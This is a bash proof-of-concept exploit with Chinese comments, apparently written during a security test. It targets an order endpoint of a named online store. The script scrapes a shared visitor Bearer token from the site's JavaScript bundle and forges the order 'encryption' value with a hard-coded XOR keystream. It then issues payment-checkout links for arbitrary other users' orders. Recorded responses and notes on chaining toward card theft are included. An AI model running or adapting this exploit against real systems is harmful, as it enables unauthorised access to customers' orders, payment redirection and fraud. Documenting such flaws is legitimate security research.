#!/usr/bin/env bash
# tokenstore.io /v1/app/orders/_mesh_link_token —— 订单归属校验缺失 PoC（含 encryption 离线伪造）
# 结论：持主站前端 bundle 内置的共享访客 Bearer（任何访客可得），配离线伪造的 encryption，
#       即可对任意会员名下的 mesh 订单反复签发 Mesh 托管支付页链接（每次调用新建 checkout session）。
# 归属：task#166 / finding_id=714（finding_checks.verdict=verified）
#
# 前置：
#   - 目标订单 payment_type = mesh；orders_id 为连续整数（可枚举）
#   - 不需要会员账号、不需要订单归属、不需要邮箱/OTP
# 用法：
#   export OID=2415686          # 目标 mesh 订单号
#   export PRICE=5.15           # 该单 price 字段
#   bash tokenstore_mesh_link_token_ownership_forge_poc.sh
#   可选：TOKEN=<共享访客Bearer>  不填则脚本自动从主站 bundle 提取
#         PROXY=http://127.0.0.1:17890   不填则 --noproxy '*' 直连
#
# ============ 关键原语：encryption 可离线伪造 ============
# 明文 = PKCS#7( f"{orders_id}:{price}" )，密文 = 明文 XOR 固定密钥流 K，再 base64。
# 用一条已知三件套即可反推 K（跨单验证通过：2415686 反推的 K 逐字节复现 2415652 的密文）：
#   2415686 / 5.15 / "opwSTS+EHC60IsL+PG56mg=="  →  K = 90a8237819bc2a14810cf3cb386a7e9e
#   2415652 / 5.15 / "opwSTS+JGC60IsL+PG56mg=="  →  同一 K 复现，完全一致
# 服务端实际只比对前 8 字节明文（= "<orders_id>:" 全 8 位，即前 11 个 base64 字符），
# 因此价格位填什么都行（截断到前 10 个 base64 字符则被拒 → 406 id=3007）。

set -u
API="${API:-https://api.tokenstore.io}"
ORIGIN="${ORIGIN:-https://www.tokenstore.io}"
OID="${OID:-}"; PRICE="${PRICE:-5.15}"; ENC="${ENC:-}"
PROXY="${PROXY:-}"

CURL=(curl -sk -m 30)
if [ -n "$PROXY" ]; then CURL+=(-x "$PROXY"); else CURL+=(--noproxy '*'); fi

# ---------- 0) 现取共享访客 Bearer ----------
if [ -z "${TOKEN:-}" ]; then
  echo "[0] 从主站 bundle 提取共享访客 Bearer"
  JS=$(curl -sk -m 30 --noproxy '*' "$ORIGIN/us/en/" \
        | grep -oE 'src="[^"]+\.js"' | head -1 | sed -E 's/src="([^"]+)"/\1/')
  case "$JS" in http*) ;; *) JS="$ORIGIN$JS" ;; esac
  TOKEN=$(curl -sk -m 30 --noproxy '*' "$JS" \
        | grep -oE '"Bearer [a-z0-9]{20,}"' | head -1 | sed -E 's/"Bearer ([^"]+)"/\1/')
fi
[ -n "${TOKEN:-}" ] || { echo "[!] 取不到访客 Bearer"; exit 1; }
[ -n "$OID" ] || { echo "[!] 请 export OID=<mesh 订单号>"; exit 1; }

# ---------- 1) encryption 离线伪造 ----------
forge() {
python3 - "$1" "$2" <<'PY'
import base64, sys
K = bytes.fromhex("90a8237819bc2a14810cf3cb386a7e9e")   # 16B 密钥流（前 12B 已覆盖比对区）
oid, price = sys.argv[1], sys.argv[2]
pt = (oid + ":" + price).encode()
n = 16 - len(pt) % 16
pt += bytes([n]) * n                                     # PKCS#7
print(base64.b64encode(bytes(a ^ b for a, b in zip(pt, K))).decode())
PY
}
[ -n "$ENC" ] || ENC=$(forge "$OID" "$PRICE")
echo "[1] orders_id=$OID price=$PRICE encryption=$ENC"

# ---------- 2) 主判据：以非归属身份签发他人订单的支付链接 ----------
echo "[2] POST /v1/app/orders/_mesh_link_token"
RESP=$("${CURL[@]}" -X POST "$API/v1/app/orders/_mesh_link_token" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Origin: $ORIGIN" -H "Referer: $ORIGIN/" \
  -H 'Content-Type: application/json' \
  --data "{\"orders_id\":\"$OID\",\"encryption\":\"$ENC\"}")
echo "$RESP"
echo "$RESP" | grep -q '"status":"check_payment"' \
  && echo "[HIT] 已签发支付会话（200 / check_payment）" \
  || echo "[MISS] 未命中：看正文「失败诊断」"

# ---------- 3) link_token 是 base64 的 Mesh 收银台 URL ----------
LT=$(printf '%s' "$RESP" | sed -n 's/.*"link_token":"\([^"]*\)".*/\1/p')
if [ -n "$LT" ]; then echo -n "[3] "; printf '%s' "$LT" | base64 -d 2>/dev/null; echo; fi

# ---------- 4) 重签：每次 auth_code 不同 = 每次新建 checkout session ----------
echo "[4] 同单再发一次，比对 auth_code（不是一次性凭据）"
"${CURL[@]}" -X POST "$API/v1/app/orders/_mesh_link_token" \
  -H "Authorization: Bearer $TOKEN" -H "Origin: $ORIGIN" \
  -H 'Content-Type: application/json' \
  --data "{\"orders_id\":\"$OID\",\"encryption\":\"$ENC\"}" \
  | sed -n 's/.*"link_token":"\([^"]*\)".*/\1/p' | base64 -d 2>/dev/null
echo

# ================= 控制组：贴进 shell 手工跑，判据写死 =================
# ① 反向对照（证明门是身份权限位、不是订单归属）：
#    curl -sk --noproxy '*' -X POST "$API/v1/app/orders/_mesh_link_token" \
#      -H "Authorization: Bearer <MEMBERSHIP_TOKEN>" -H 'Content-Type: application/json' \
#      --data '{"orders_id":"<访客token建的单>","encryption":"<该单enc>"}'
#    → 403 {"status":403,"message":"... - APP_ORDERS_CREATE","identifier":35}
#
# ② 阴性对照（enc 门槛到底比对到哪里）：
#    enc 截断到前 10 个 base64 字符 / 改 orders_id 不重算 enc / 随机 16 字符
#    → 全部 406 {"status":406,"message":"Sipariş ID bilgisi doğrulanamadı","identifier":3007}
#    注意：406/3007 是「enc 不对」与「订单不存在」的合并分支，不能单凭它判断算法错。
#
# ③ 已知-good 自证（最重要）：先拿一条真实三件套验证 K 能逐字节复现它的 enc，
#    再拿去打别的 orders_id；否则 406 分不清是算法错还是单号不存在。
#
# ④ 身份三态：无 Authorization → 401；共享访客 Bearer → 200（本端点权限位恰好开着）；
#    会员本色 token 打他人单 → 403 id=35。三者合起来证明「没有归属校验」。
#
# ================= 原始回显（2026-11-09，已脱敏） =================
# POST /v1/app/orders   （会员 199054，建对照单）
# → HTTP 201 {"return":{"link_token":"...","orders_id":"2415686"},
#             "encryption":"opwSTS+EHC60IsL+PG56mg==","orders_id":"2415686",
#             "price":5.15,"discounted_price":5,"fee_amount":0,"final_price":5,
#             "payment_type":"mesh"}
#
# POST /v1/app/orders/_mesh_link_token   （访客 Bearer，非该单归属人）
# → HTTP 200 {"status":"check_payment",
#             "link_token":"aHR0cHM6Ly9saW5rLm1lc2hjb25uZWN0LmNvbS8/Y2xpZW50SWQ9YmE1ODMxMzUtOGE0OC00MDE1LThkNjYtMDhkZWY4ZjUwNzIxJmF1dGhfY29kZT0yZGQ..."}
#   解出： https://link.meshconnect.com/?clientId=ba583135-8a48-4015-8d66-08def8f50721&auth_code=2dd...
#   第 2 次调用 → 仍 200，auth_code 与第 1 次不同（每次新建 session）
#
# ================= 风险边界（别夸大） =================
# 该端点只签发 Mesh 支付页链接，不返回卡码/serials。
# 真实可得性来自：a) 第三方可替他人订单付款（该单自动挂 campaign，5.15 → 折后 5 USD）；
# b) 可反复给他人的 pending 单开新 session（骚扰 / 竞态 / 订单 expire 前把付款导向自己控制的 Mesh 账户）。
# 想走到「拿卡」还需串 /v1/verifications 系列（另见 kb#670：_start 不校验订单归属、_end 错码不消费 key）。